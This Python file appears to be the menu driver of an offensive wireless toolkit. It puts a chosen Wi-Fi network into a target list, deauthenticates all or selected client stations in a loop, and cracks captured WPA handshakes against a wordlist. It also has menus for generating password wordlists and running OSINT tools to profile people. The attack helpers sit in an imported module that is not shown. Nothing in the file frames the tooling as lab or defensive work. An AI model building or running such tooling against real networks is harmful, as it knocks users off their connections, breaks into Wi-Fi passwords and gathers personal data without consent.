import subprocess
import time
from colorama import init, Fore, Style
import definitions as defs
init(autoreset=True)
defs.check_root()
print(Fore.RED + Style.BRIGHT + "\n[!] Starting Deauthentication Attack Script\n")
print(Fore.RED + Style.BRIGHT + "[!] Deleting old capture files\n")
subprocess.run(["rm", "-rf", "capture-01.cap", "firstcapture-01.cap","capture-01.csv", "capture-01.kismet.csv", "capture-01.kismet.netxml", "capture-01.log.csv", "firstcapture-01.csv", "firstcapture-01.kismet.csv", "firstcapture-01.kismet.netxml", "firstcapture-01.log.csv"])
subprocess.run(["clear"])

defs.bannerprint()
input(Fore.YELLOW + "\nPress Enter to check dependencies...\n")
defs.check_dependencies()
time.sleep(2)
subprocess.run(["clear"])

choice = 0
while True:
    try:
        if choice==0:
            choice=defs.main_menu()

        if choice == "1":
            wirelesschoice=defs.wireless_menu()

            if wirelesschoice == "1":
                print(Style.BRIGHT + Fore.RED + "\n[!] Enabling wlan0mon interface...\n")
                defs.wlan0mon_on()
                continue
            elif wirelesschoice == "2":
                timeout=input(Fore.YELLOW + "Enter scan duration in seconds (e.g., 10): ")
                if not timeout:
                    timeout = 10
                else:
                    timeout = int(timeout)
                
                print(Style.BRIGHT + Fore.RED + f"\n[!] Scanning for WiFi networks for {timeout} seconds...\n")
                allwifis = defs.airodump_all(timeout)
                usrwifichoice=int(input(Fore.YELLOW + "\nEnter the index number of the target WiFi network: "))
                subprocess.run(["rm", "-rf", "firstcapture-01.cap", "firstcapture-01.csv", "firstcapture-01.kismet.csv", "firstcapture-01.kismet.netxml", "firstcapture-01.log.csv"])
                bssid, channel, essid = allwifis[usrwifichoice - 1]
                print(Style.BRIGHT + Fore.RED + f"\n[!] You have selected:\nBSSID: {bssid}\nChannel: {channel}\nESSID: {essid}\n")
                
                continue
            elif wirelesschoice == "3":
                defs.airodump_target(bssid, channel)
                print(Style.DIM + Fore.YELLOW + "\n[!] Waiting 10 seconds to capture stations...\n")
                time.sleep(10)
                station_adress_attacked=[]
                station_address_all=[]
                print(Style.BRIGHT + Fore.RED + "\n[!] Starting Deauthentication Attack...\n")
                print(Style.BRIGHT + Fore.RED + "\n[!] press ctrl - c when you want to exit\n")
                while True:
                    try:
                        station_address_all=defs.getstationsfromcsv()
                        for station_mac in station_address_all:
                            if station_mac not in station_adress_attacked:
                                defs.deauth_attacktarget(bssid, station_mac,0)
                                station_adress_attacked.append(station_mac)
                    except KeyboardInterrupt:
                        print(Style.BRIGHT + Fore.RED + "\n[!] Stopping Deauthentication Attack...\n")
                        defs.wlan0mon_off()
                        defs.wlan0mon_on()  
                        removefiles=input(Fore.YELLOW + "\nDo you want to delete the capture files? (y/n): ")
                        if removefiles.lower() == 'y':
                            subprocess.run(["rm", "-rf", "capture-01.cap", "capture-01.csv", "capture-01.kismet.csv", "capture-01.kismet.netxml", "capture-01.log.csv"])
                        break
                continue
            elif wirelesschoice == "4":
                defs.airodump_target(bssid, channel)
                print(Style.DIM + Fore.YELLOW + "\n[!] Waiting 10 seconds to capture stations...\n")
                time.sleep(10)
                station_address_all=[]
                station_address_targeted=[]
                number_of_packets=int(input(Fore.GREEN + "\nNumber of pockets to send to each station (suggested 1000): "))
                if not number_of_packets:
                    number_of_packets=5
                print(Style.BRIGHT + Fore.RED + "\n[!] Starting Deauthentication Attack...\n")
                
                station_address_all=defs.getstationsfromcsv()
                for i in range(len(station_address_all)):
                    print(Style.BRIGHT + Fore.YELLOW + f"[{i+1}] Station MAC: {station_address_all[i]}")

                stationschoice=map(int, input(Fore.YELLOW + "\nEnter the index numbers of the target stations separated by spaces: ").split())
                for i in stationschoice:
                    station_address_targeted.append(station_address_all[i-1])
                
                process=[]
                for station_mac in station_address_targeted:
                    process.append(defs.deauth_attacktarget(bssid, station_mac,number_of_packets))

                input(Fore.YELLOW + "\nPress Enter to stop the Deauthentication Attack...\n")
                print(Style.BRIGHT + Fore.RED + "\n[!] Stopping Deauthentication Attack...\n")
                defs.wlan0mon_off()
                defs.wlan0mon_on()
                removefiles=input(Fore.YELLOW + "\nDo you want to delete the capture files? (y/n): ")
                if removefiles.lower() == 'y':
                    subprocess.run(["rm", "-rf", "capture-01.cap", "capture-01.csv", "capture-01.kismet.csv", "capture-01.kismet.netxml", "capture-01.log.csv"])
                continue
            elif wirelesschoice == "5":
                handshakefile = input(Fore.YELLOW + "\nEnter the path to the handshake file: ")
                if not handshakefile:
                    handshakefile="capture-01.cap"
                wordlistfile = input(Fore.YELLOW + "\nEnter the path to the wordlist file: ")
                if not wordlistfile:
                    wordlistfile="wordlist.txt"
                defs.crack_wpa(handshakefile, wordlistfile)
                continue
            elif wirelesschoice == "6":
                print(Style.BRIGHT + Fore.RED + "\n[!] Disabling wlan0mon interface...\n")
                defs.wlan0mon_off()
                continue
            elif wirelesschoice == "7":
                choice=0
                continue
            else:
                print(Fore.RED + Style.BRIGHT + "\n[!] Invalid choice. Please try again.\n")
                choice=0

        if choice == "2":
            choice=defs.wordlist_menu()

            if choice == "1":
                defs.crunch_wordlist()
                continue
            if choice == "2":
                defs.cupp_wordlist()
                continue
            if choice == "3":
                defs.cewl_wordlist()
                continue
            if choice == "4":
                choice=0
                continue
            else:
                print(Fore.RED + Style.BRIGHT + "\n[!] Invalid choice. Please try again.\n")
                choice=0
        
        if choice == "3":
            osintchoice=defs.osint_menu()

            if osintchoice == "1":
                defs.theharvester()
                continue
            elif osintchoice == "2":
                defs.sherlock_osint()
                continue
            elif osintchoice == "3":
                defs.exiftool_osint()
                continue
            elif osintchoice == "4":
                choice=0
                continue
            else:
                print(Fore.RED + Style.BRIGHT + "\n[!] Invalid choice. Please try again.\n")
                choice=0
        
        else:
            print(Fore.RED + Style.BRIGHT + "\n[!] Invalid choice. Please try again.\n")
            choice=0

    except KeyboardInterrupt:
        print(Style.BRIGHT + Fore.RED + "\n[!] cleaning up\n")
        print(Style.BRIGHT + Fore.RED + "\n[!] Disabling wlan0mon interface...\n")
        defs.wlan0mon_off()
        subprocess.run(["rm", "-rf", "capture-01.cap", "firstcapture-01.cap","capture-01.csv", "capture-01.kismet.csv", "capture-01.kismet.netxml", "capture-01.log.csv", "firstcapture-01.csv", "firstcapture-01.kismet.csv", "firstcapture-01.kismet.netxml", "firstcapture-01.log.csv"])
        subprocess.run(["clear"])
        break
        
